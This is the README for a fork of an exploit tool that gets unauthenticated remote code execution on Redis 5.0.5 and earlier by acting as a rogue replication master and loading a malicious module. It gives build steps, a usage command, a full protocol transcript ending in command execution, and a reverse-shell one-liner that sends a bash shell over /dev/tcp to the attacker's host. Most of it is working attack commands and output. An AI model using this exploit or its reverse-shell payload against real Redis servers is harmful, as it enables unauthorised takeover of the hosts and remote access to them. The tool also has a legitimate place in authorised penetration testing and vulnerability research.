# redis-rogue-getshell

Fork of [vulhub/redis-rogue-getshell](https://github.com/vulhub/redis-rogue-getshell), originally inspired by [Redis post-exploitation](https://2018.zeronights.ru/wp-content/uploads/materials/15-redis-post-exploitation.pdf).

Unauthenticated RCE for Redis ≤ 5.0.5 via rogue master replication and module loading.

**Changes from upstream:**

- Fixed `exp.c` compilation errors (missing `string.h`, `arpa/inet.h`; `fgets` buffer size bug; uninitialized output buffer; `execve` null argv)
- Human-readable protocol output by default (`-v` for raw bytes)
- Reverse shell detection — skips blocking `recv()` for shell payloads
- `MODULE LOAD` response checking with graceful fallback if already loaded

## Requirements

Python 3, gcc, make

## Build

```bash
cd RedisModulesSDK/exp
make
cp exp.so ../../
```

## Usage

```bash
python redis-master.py -r <target> -L <lhost> -f exp.so -c "id"
```

```
>> SLAVEOF <lhost>  21000
<< +OK
>> CONFIG SET dbfilename exp.so
<< +OK
<< PING
<< REPLCONF listening-port 6379
<< REPLCONF capa eof capa psync2
<< PSYNC 79c4c8e99d6874a070896e241ba329f5b4ddd487 1
>> MODULE LOAD ./exp.so
<< +OK
[+] Module loaded successfully
>> SLAVEOF NO ONE
<< +OK
>> CONFIG SET dbfilename dump.rdb
<< +OK
>> system.exec id
<< uid=1001(user) gid=1001(user) groups=1001(user)

uid=1001(user) gid=1001(user) groups=1001(user)

>> MODULE UNLOAD system
<< +OK
```

![](1.png)

**Reverse shell:**

```bash
python redis-master.py -r <target> -L <lhost> -f exp.so \
  -c "bash -c 'bash -i >& /dev/tcp/<lhost>/4444 0>&1'"
```

**Options:**

```
-r RHOST    target host
-p RPORT    target redis port (default 6379)
-L LHOST    rogue server ip
-P LPORT    rogue server listen port (default 21000)
-f FILE     module to load (default exp.so)
-c COMMAND  command to execute (default id)
-a AUTH     redis password
-v          raw protocol output
```

## Thanks

- [vulhub](https://github.com/vulhub)'s redis-rogue-getshell: <https://github.com/vulhub/redis-rogue-getshell>
- [n0b0dyCN](https://github.com/n0b0dyCN)'s redis-rogue-server: <https://github.com/n0b0dyCN/redis-rogue-server>
- [RicterZ](https://github.com/RicterZ)'s redis exec module: <https://github.com/RicterZ/RedisModules-ExecuteCommand> (deleted)
